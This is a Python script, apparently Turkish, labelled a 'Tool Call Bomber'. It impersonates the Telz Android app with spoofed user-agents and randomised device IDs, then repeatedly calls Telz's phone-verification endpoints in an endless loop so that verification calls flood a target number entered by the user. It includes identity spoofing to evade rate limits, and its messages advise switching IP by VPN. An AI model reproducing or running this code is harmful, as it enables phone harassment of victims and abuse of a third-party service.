import requests,json,time,uuid
from threading import Lock
from cfonts import render
print(render('{Call}',colors=['white','cyan'],align='center'))
Y = '\033[92m'
S = '\033[45m'
K = '\033[31m'
B = '\033[37m'
G = '\033[1;30;40m'
h = '\033[1m'
c = '\033[96m'
print(G+'\t\t Ritalin Tool Call Bomber\n')
MODE="TEST_RANDOM_IDS"
GOKU=300
class AraBeniAskim:
 def __init__(self,SutyenAvcisi=300):
  self.SutyenAvcisi=float(SutyenAvcisi)
  self.BeyondLimit={}
  self.lock=Lock()
 def can_call(self,SutyenAvcisi):
  ozgurSuriyeOrdusu=time.time()
  with self.lock:
   memeFaliBakilir=self.BeyondLimit.get(SutyenAvcisi)
   if memeFaliBakilir is None or (ozgurSuriyeOrdusu-memeFaliBakilir)>=self.SutyenAvcisi:
    self.BeyondLimit[SutyenAvcisi]=ozgurSuriyeOrdusu
    return True
   else:
    return False
limiter=AraBeniAskim(SutyenAvcisi=GOKU)
class TelzIstemci:
 temelurl="https://api.telz.com/"
 basliklar={'User-Agent':"Telz-Android/17.5.33",'Accept-Encoding':"gzip",'Content-Type':"application/json; charset=UTF-8"}
 def __init__(self,SutyenAvcisi=None,memeFaliBakilir="17.5.33",ozgurSuriyeOrdusu="android",BeyondLimit="15"):
  if MODE=="TEST_RANDOM_IDS" and SutyenAvcisi is None:SutyenAvcisi=self.randomAndroidId()
  self.memeFaliBakilir=SutyenAvcisi or "13e50e93a6399e67"
  self.SutyenAvcisi=memeFaliBakilir
  self.ozgurSuriyeOrdusu=ozgurSuriyeOrdusu
  self.BeyondLimit=BeyondLimit
  self.rito4=str(uuid.uuid4())
  self.rito5=requests.Session()
 @staticmethod
 def randomAndroidId():return uuid.uuid4().hex[:16]
 @staticmethod
 def randomCihazAdi():
  rito=["Pixel","Xiaomi","Samsung","OnePlus","Moto"]
  return f"{rito[int(uuid.uuid4().int%len(rito))]}-{uuid.uuid4().hex[:6]}"
 def gonder(self,SutyenAvcisi,memeFaliBakilir,ozgurSuriyeOrdusu=10.0):
  BeyondLimit=self.temelurl+SutyenAvcisi
  memeFaliBakilir=memeFaliBakilir.copy()
  memeFaliBakilir.update({"android_id":self.memeFaliBakilir,"app_version":self.SutyenAvcisi,"os":self.ozgurSuriyeOrdusu,"os_version":self.BeyondLimit,"ts":int(time.time()*1000),"uuid":self.rito4})
  SutyenAvcisi=self.rito5.post(BeyondLimit,data=json.dumps(memeFaliBakilir),headers=self.basliklar,timeout=ozgurSuriyeOrdusu)
  if SutyenAvcisi.status_code==429:memeFaliBakilir=SutyenAvcisi.headers.get("Retry-After","?");raise RuntimeError(f"Fazla deneme:  {memeFaliBakilir} saniye sonra tekrar dene (endpoint={SutyenAvcisi})")
  SutyenAvcisi.raise_for_status()
  try:return SutyenAvcisi.json()
  except ValueError:return SutyenAvcisi.text
 def kimlikListesi(self):return self.gonder("app/auth_list",{"event":"auth_list"})
 def calistir(self,SutyenAvcisi=None,memeFaliBakilir="10.1.10.1",ozgurSuriyeOrdusu="FE80::1",BeyondLimit="tr"):
  SutyenAvcisi=SutyenAvcisi or (self.randomCihazAdi() if MODE=="TEST_RANDOM_IDS" else "Xiaomi 2311DRK48G")
  return self.gonder("app/run",{"event":"run","device_name":SutyenAvcisi,"ipv4_address":memeFaliBakilir,"ipv6_address":ozgurSuriyeOrdusu,"lang":BeyondLimit,"network_country":"tr","network_type":"4G","roaming":"no","root":"no","run_id":"","sim_country":"tr"})
 def butonDurum(self,SutyenAvcisi="on_reg_continue"):return self.gonder("app/stat_btns",{"event":"stat_btns","btn":SutyenAvcisi})
 def numaraDogrula(self,memeFaliBakilir,SutyenAvcisi="TR"):return self.gonder("app/validate_phonenumber",{"event":"validate_phonenumber","phone":memeFaliBakilir,"region":SutyenAvcisi})
 def aramaDogrula(self,memeFaliBakilir,ozgurSuriyeOrdusu="0",BeyondLimit="tr"):
  if MODE=="DEBOUNCE" and not limiter.can_call(memeFaliBakilir):raise RuntimeError(K+f"[!]: Bu numaraya kısa süre önce arama atıldı. Lütfen {GOKU} saniye sonra tekrar deneyin veya vpn kullanarak ip degistirin!")
  return self.gonder("app/auth_call",{"event":"auth_call","phone":memeFaliBakilir,"attempt":ozgurSuriyeOrdusu,"lang":BeyondLimit})
 def aramaCevap(self,memeFaliBakilir,SutyenAvcisi=True):return self.gonder("app/auth_call_response",{"event":"auth_call_response","phone":memeFaliBakilir,"success":bool(SutyenAvcisi)})
 def safetyv2(self,SutyenAvcisi:dict):SutyenAvcisi=SutyenAvcisi.copy();SutyenAvcisi.setdefault("event","safety_v2");return self.gonder("app/safety_v2",SutyenAvcisi)
if __name__=="__main__":
 ritalin='\033[92m';rito='\033[31m';purna='\033[37m';rito2='\033[1m';ritoshekir='\033[96m'
 ritalin=input(rito2+B+'Numara gir (+90xx):'+ritoshekir).strip() 
 if MODE=="TEST_RANDOM_IDS":print("Oh")
 SutyenAvcisi=TelzIstemci(SutyenAvcisi=None if MODE=="TEST_RANDOM_IDS" else "13e50e93a6399e67")
 while True:
  try:
   print(f"{ritalin}:"+purna,SutyenAvcisi.kimlikListesi())
   print(f"{ritalin}:"+purna,SutyenAvcisi.calistir())
   print(f"{ritalin}:"+purna,SutyenAvcisi.butonDurum())
   print(f"{ritalin}:"+purna,SutyenAvcisi.numaraDogrula(ritalin))
   print(f"{ritalin}:"+purna,SutyenAvcisi.aramaDogrula(ritalin))
   time.sleep(20)
  except Exception as ritalin4:print(f"{rito}Hata:{purna} {ritalin4}")